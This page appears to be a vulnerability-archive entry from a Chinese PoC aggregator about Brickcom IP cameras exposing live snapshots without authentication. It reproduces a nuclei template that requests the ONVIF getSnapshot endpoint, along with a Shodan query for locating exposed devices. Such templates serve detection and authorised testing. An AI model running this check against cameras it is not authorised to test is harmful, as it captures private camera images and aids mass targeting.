---
title: 'brickcom-camera-unauth-snapshot: Brickcom Camera - Unauthenticated Snapshot Access'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Brickcom Camera
published: '2026-03-25'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/brickcom-camera-unauth-snapshot.yaml
biupoc_url: https://poc.biu.life/ti/fPruRq0FfLckORlelHsIQ0KXmRbVA5b52a_p2zC7YNRLAaRm2f8xYEgJfTTolCI3U6k2IGLQLwF3wygmb8XId6MAq-ZUCgiZcxWVnTufPVbwD1tELIFspAS9
references:
- https://pentest-tools.com/vulnerabilities-exploits/brickcom-camera-unauthenticated-snapshot-access_29040
- https://github.com/projectdiscovery/nuclei-templates/issues/15536
- https://cxsecurity.com/issue/WLB-2026020031
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/23199152982
- https://www.brickcom.com/support/faq_contents.php?id=28
- https://www.exploit-db.com/exploits/39696
- https://threatprotect.qualys.com/2017/06/27/brickcom-devices-multiple-security-vulnerabilities/
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=31285
---

# brickcom-camera-unauth-snapshot: Brickcom Camera - Unauthenticated Snapshot Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fPruRq0FfLckORlelHsIQ0KXmRbVA5b52a_p2zC7YNRLAaRm2f8xYEgJfTTolCI3U6k2IGLQLwF3wygmb8XId6MAq-ZUCgiZcxWVnTufPVbwD1tELIFspAS9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Brickcom Camera
- **收录日期**：2026-03-25
- **PoC 状态**：Public

## 描述

Detected Brickcom IP cameras was exposed live camera snapshots without authentication via the ONVIF media endpoint.

## PoC

```yaml
id: brickcom-camera-unauth-snapshot

info:
  name: Brickcom Camera - Unauthenticated Snapshot Access
  author: 0xr2r
  severity: high
  description: |
    Detected Brickcom IP cameras was exposed live camera snapshots without authentication via the ONVIF media endpoint.
  reference:
    - https://cxsecurity.com/issue/WLB-2026020031
  metadata:
    verified: true
    max-request: 2
    shodan-query: 'realm="Brickcom"'
  tags: iot,camera,default-login,exposure,unauth

http:
  - method: GET
    path:
      - "{{BaseURL}}/ONVIF/media.cgi?action=getSnapshot"
      - "{{BaseURL}}/ONVIF/media.cgi?action=getSnapshot&channel=1"

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        part: header
        words:
          - "image/jpeg"
# digest: 4b0a004830460221009c631e06a6c5003abf641e86099cd3968caabc0120a5d10faeb128f51d7506a6022100ccf46ae904671d341e6107fa61172789c66c6d10555f7ff6f82eb236be859c40:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_brickcom-camera-unauth-snapshot-brickcom-camera-unauthenticated-snapshot-access.yaml`](../../pocs/2026/2026_brickcom-camera-unauth-snapshot-brickcom-camera-unauthenticated-snapshot-access.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/brickcom-camera-unauth-snapshot.yaml
- https://pentest-tools.com/vulnerabilities-exploits/brickcom-camera-unauthenticated-snapshot-access_29040
- https://github.com/projectdiscovery/nuclei-templates/issues/15536
- https://cxsecurity.com/issue/WLB-2026020031
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/23199152982
- https://www.brickcom.com/support/faq_contents.php?id=28
- https://www.exploit-db.com/exploits/39696
- https://threatprotect.qualys.com/2017/06/27/brickcom-devices-multiple-security-vulnerabilities/
- https://www.broadcom.com/support/security-center/attacksignatures/detail?asid=31285
